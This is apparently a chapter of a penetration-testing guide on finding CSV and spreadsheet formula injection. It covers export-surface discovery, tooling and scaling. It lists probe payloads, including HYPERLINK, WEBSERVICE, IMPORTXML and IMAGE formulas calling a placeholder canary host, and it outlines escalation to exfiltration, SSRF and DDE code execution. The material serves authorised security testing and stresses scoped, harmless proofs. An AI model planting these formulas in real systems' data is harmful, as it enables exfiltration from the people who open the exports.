# Methodology & Tooling

A repeatable workflow for finding formula injection at scale, plus the tooling for each
step. The defining discipline of this class: **always test against the real downloaded
artifact, in the engine your victim uses, including a save-and-reopen pass.**

Legend: `‹…›` placeholder · `▸` · `⚑` · `★`.

---

## End-to-end workflow

### 1. Find the export surface
- Crawl/proxy the whole app (Burp/Caido/ZAP) and look for anything that emits a file:
  buttons/links/endpoints with `export`, `download`, `csv`, `xls`, `xlsx`, `tsv`,
  `report`, `audit`, `extract`, `format=csv`, `output=excel`.
- Flag responses with `Content-Type: text/csv`,
  `application/vnd.ms-excel`,
  `application/vnd.openxmlformats-officedocument.spreadsheetml.sheet`, or
  `Content-Disposition: attachment; filename=*.csv/.xls*`.
- List **admin-only** exports you can *influence* but not trigger → second-order (`02`).
- **Map each export back to the input fields it contains** — that is your injection list.

### 2. Plant per-field markers
- Put a unique, self-identifying probe in every candidate field so a fire tells you exactly
  which field/column is live:
  ```
  =1+1+csvinj_‹field›        ="csvinj_‹field›_"&(1+1)
  ```
- For **blind/second-order** exports, plant an **out-of-band** probe per field
  (`=HYPERLINK`/`=WEBSERVICE`/`=IMPORTXML` to `http://‹CANARY›.oast.site/?f=‹field›`) and
  watch your collaborator. A hit reveals which field reached which privileged export.

### 3. Generate and open the real export
- Trigger the export, **download the file**, and open it in the engine(s) your victims use
  — Excel, LibreOffice Calc, Google Sheets (import the CSV), Apple Numbers. Do **not** judge
  from the server response alone.
- Read the **raw bytes** of the file to see the exporter's neutralization (`'` prefix?
  quote-wrap? doubled quotes? tab-prefix? stripped `=`?) — fingerprint it (`05`).

### 4. Confirm evaluation + classify the neutralizer
- `=1+1`→`2` ⇒ live. Literal `=1+1` ⇒ text/neutralized → go to `05`.
- **Run the save-and-reopen regression** (`05` §5): open, Save As CSV, reopen, recheck. A
  neutralizer that passes the first open often fails here.
- Detect **server-side evaluation**: if a preview/convert/thumbnail shows a *computed*
  value (`2`, a timestamp), the engine runs on the target's box (`06` §server-side).

### 5. Pick impact by engine, weaponize minimally
- GS → exfil/SSRF (`IMPORT*`/`IMAGE`); LO → exfil + file read (`WEBSERVICE`); XL →
  `HYPERLINK` exfil then DDE RCE ceiling; NM → phishing. Match payload to engine (`04`).
- If a filter blocks a lead char or keyword, climb the bypass ladder (`05`).

### 6. Document with honest severity
- Minimal safe PoC (`=1+1`, `calc.exe`, own canary cells/host), engine + settings +
  prompts, who opens the file, highest demonstrated rung (`06` checklist).

---

## Generating test exports fast

- **Round-trip your own file.** Create a CSV with the full trigger-char/bypass matrix and
  import it (where an import exists) to test the import path independently of the export
  path (`02`, `05`).
- **Build a probe matrix** — one row per `{lead char × function × engine}` so one opened
  file shows you everything at once:
  ```
  =1+1
  +1+1
  -1+1
  @SUM(1+1)
  <TAB>=1+1
  ＝1+1
  =HYPERLINK("http://‹CANARY›/hl","x")
  =WEBSERVICE("http://‹CANARY›/ws")
  =IMPORTXML("http://‹CANARY›/ix","//a")
  =IMAGE("http://‹CANARY›/img.png")
  ```
  Open it in each engine and watch which rows render a result and which call your canary.
- **CSV-injection helpers:** `csv_injection` payload lists in PayloadsAllTheThings /
  SecLists; generate files with a short Python script (`csv` module) rather than hand-
  editing (control chars are easy to mangle in an editor).

---

## Tooling

### Proxy / discovery
- **Burp Suite / Caido / ZAP** — find export endpoints, replay with injected fields, and
  **Collaborator / interactsh** for out-of-band `WEBSERVICE`/`IMPORT*`/`HYPERLINK` hits.
- **Crawlers / param discovery:** `katana`, `hakrawler`, `gau`, `waybackurls` to surface
  `export`/`download` routes across a wide scope; `gf`/`grep` for the CSV content-types.

### Out-of-band / callbacks ★
- **Burp Collaborator**, **interactsh**, or your own logging endpoint — essential for
  blind, second-order, and SSRF confirmation (DNS often resolves when HTTP is filtered).
- Use a **unique subdomain/path per field** so a callback pinpoints the vulnerable input.

### Opening / verifying (the real test)
- **Microsoft Excel** (Windows) — the only way to truly verify DDE behaviour, Protected
  View, and the save-and-reopen reactivation.
- **LibreOffice Calc** (`soffice`) — cross-platform; verify `WEBSERVICE`/`file://`/`DDE()`;
  scriptable headless (`soffice --headless --convert-to`) to mimic a server-side engine.
- **Google Sheets** — import the CSV (not Forms) to test `IMPORT*`/`IMAGE` and the
  external-access prompt behaviour.
- **Apple Numbers** — verify `HYPERLINK` phishing for Mac victim populations.

### Scanners / automation
- **Nuclei** — templated checks for known CSV-injection-prone export endpoints/CVEs.
- Lightweight **custom script**: enumerate export endpoints, inject the probe matrix in
  each field, download, and grep the raw bytes for an unneutralized leading trigger char.
  ```bash
  # pseudo: for each field → set to '=1+1+csvinj_<f>' → GET the export → check raw bytes
  curl -s "‹export-url›" | grep -aE '(^|,|")\s*[=+\-@\x09\x0d]' && echo "UNNEUTRALIZED LEAD"
  ```
  ⚑ A raw-byte match ≠ exploitable — still open the file in the real engine and confirm
  evaluation (and the engine the victim actually uses).

### Reference / payloads
- OWASP **CSV Injection** (community) + **WSTG** "Testing for CSV Injection".
- MITRE **CWE-1236**.
- **PayloadsAllTheThings** "CSV Injection"; **SecLists** formula-injection lists.
- Bishop Fox **"Server-Side Spreadsheet Injection"** (server-side eval → SSRF/RCE).
- NotSoSecure **"Data Exfiltration via Formula Injection"**; the OWASP Toronto
  **"Export to RCE"** deck (DDE/exfil payloads).
- Vendor function docs (Excel `HYPERLINK`/`WEBSERVICE`, LibreOffice `WEBSERVICE`/`DDE`,
  Google Sheets `IMPORTXML`/`IMPORTDATA`/`IMAGE`) to confirm current behaviour per engine.

---

## Scaling across a wide scope

```
crawl → find every export/download endpoint → map fields feeding each export
  → plant a per-field OOB probe (=HYPERLINK/=WEBSERVICE/=IMPORTXML → unique canary)
  → trigger exports you can; note admin-only ones as second-order
  → open the downloaded artifacts in Excel + LibreOffice + Sheets(import) + Numbers
  → confirm =1+1→2, then save-and-reopen regression
  → bucket by engine → weaponize (exfil/SSRF/file-read/DDE) → honest severity writeup
```

> ⚑ A rendered `2` in *your* viewer is not impact. Keep activity in scope: plant canaries
> only in your own records, route callbacks to your own host, use `calc.exe` for any DDE
> PoC, and never exfiltrate real users' rows to demonstrate. Respect program rate limits
> and out-of-scope lists.
